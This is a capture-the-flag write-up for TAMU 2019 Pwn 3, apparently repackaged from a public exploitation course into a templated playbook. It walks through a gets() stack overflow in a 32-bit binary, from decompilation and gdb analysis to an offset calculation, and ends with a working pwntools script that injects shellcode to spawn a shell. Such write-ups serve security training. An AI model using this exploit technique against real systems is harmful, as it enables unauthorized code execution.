# Tamu 2019 Pwn 3

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-898578174FE5259A`
> Repository: guyinatuxedo/nightmare
> Original path: modules/06-bof_shellcode/tamu19_pwn3/readme.md
> Source: https://github.com/guyinatuxedo/nightmare/blob/c1d643aeade6893944fea413694dbd46f56fa197/modules/06-bof_shellcode/tamu19_pwn3/readme.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `buffer_overflow`
**Platform:** Unknown
**Difficulty:** 

## Description

Public write-up for Tamu 2019 Pwn 3.

## Concept

Reproduce the documented solution for Tamu 2019 Pwn 3 and recover the flag.

## Objective

Reproduce the documented solution for Tamu 2019 Pwn 3 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

python, pwntools, gdb, file, ghidra

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

```bash
file pwn3
pwn3: ELF 32-bit LSB shared object, Intel 80386, version 1 (SYSV), dynamically linked, interpreter /lib/ld-, for GNU/Linux 3.2.0, BuildID[sha1]=6ea573b4a0896b428db719747b139e6458d440a0, not stripped
./pwn3
Take this, you might need it on your journey 0xffa1c61e!
15935728
```

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

Documented artifact:
/* WARNING: Type propagation algorithm not settling */

undefined4 main(void)

{
  int iVar1;
  
  iVar1 = __x86.get_pc_thunk.ax(&stack0x00000004);
  setvbuf((FILE *)(*(FILE **)(iVar1 + 0x19fd))->_flags,(char *)0x2,0,0);
  echo();
  return 0;
}

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

Documented artifact:
/* WARNING: Function: __x86.get_pc_thunk.bx replaced with injection: get_pc_thunk_bx */

void echo(void)

{
  char input [294];
  
  printf("Take this, you might need it on your journey %p!\n",input);
  gets(input);
  return;
}

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

**Expected:** gef➤  disas echo
Dump of assembler code for function echo:
   0x0000059d :	push   ebp
   0x0000059e :	mov    ebp,esp
   0x000005a0 :	push   ebx
   0x000005a1 :	sub    esp,0x134
   0x000005a7 :	call   0x4a0 
   0x000005ac :	add    ebx,0x1a20
   0x000005b2 :	sub    esp,0x8
   0x000005b5 :	lea    eax,[ebp-0x12a]
   0x000005bb :	push   eax
   0x000005bc :	lea    eax,[ebx-0x191c]
   0x000005c2 :	push   eax
   0x000005c3 :	call   0x410 
   0x000005c8 :	add    esp,0x10
   0x000005cb :	sub    esp,0xc
   0x000005ce :	lea    eax,[ebp-0x12a]
   0x000005d4 :	push   eax
   0x000005d5 :	call   0x420 
   0x000005da :	add    esp,0x10
   0x000005dd :	nop
   0x000005de :	mov    ebx,DWORD PTR [ebp-0x4]
   0x000005e1 :	leave  
   0x000005e2 :	ret    
End of assembler dump.
gef➤  b *echo+61
Breakpoint 1 at 0x5da
gef➤  r
Starting program: /Hackery/pod/modules/bof_shellcode/tamu19_pwn3/pwn3 
Take this, you might need it on your journey 0xffffcf3e!
15935728
[ Legend: Modified register | Code | Heap | Stack | String ]
────────────────────────────────────────

### exploitation: Documented command 5

Run the documented command 5 and inspect its output.

Documented artifact:
>>> hex(0xffffd06c - 0xffffcf3e)
'0x12e'

### exploitation: Documented command 6

Run the documented command 6 and inspect its output.

```text
from pwn import *

target = process('./pwn3')

# Print out the text, up to the address of the start of our input
print target.recvuntil("journey ")

# Scan in the rest of the line
leak = target.recvline()

# Strip away the characters not part of our address
shellcodeAdr = int(leak.strip("!\n"), 16)

# Make the payload
payload = ""
payload += asm(shellcraft.i386.linux.sh())
# Pad the rest of the space to the return address with zeroes
payload += "0"*(0x12e - len(payload))
# Overwrite the return address with te leaked address which points to the start of our shellcode
payload += p32(shellcodeAdr)

# Send the payload
target.sendline(payload)

# Drop to an interactive shell to use our newly popped shell
target.interactive()
```

## Source

- Repository: `guyinatuxedo/nightmare`
- Path: `modules/06-bof_shellcode/tamu19_pwn3/readme.md`
- Commit: `c1d643aeade6893944fea413694dbd46f56fa197`
- URL: https://github.com/guyinatuxedo/nightmare/blob/c1d643aeade6893944fea413694dbd46f56fa197/modules/06-bof_shellcode/tamu19_pwn3/readme.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
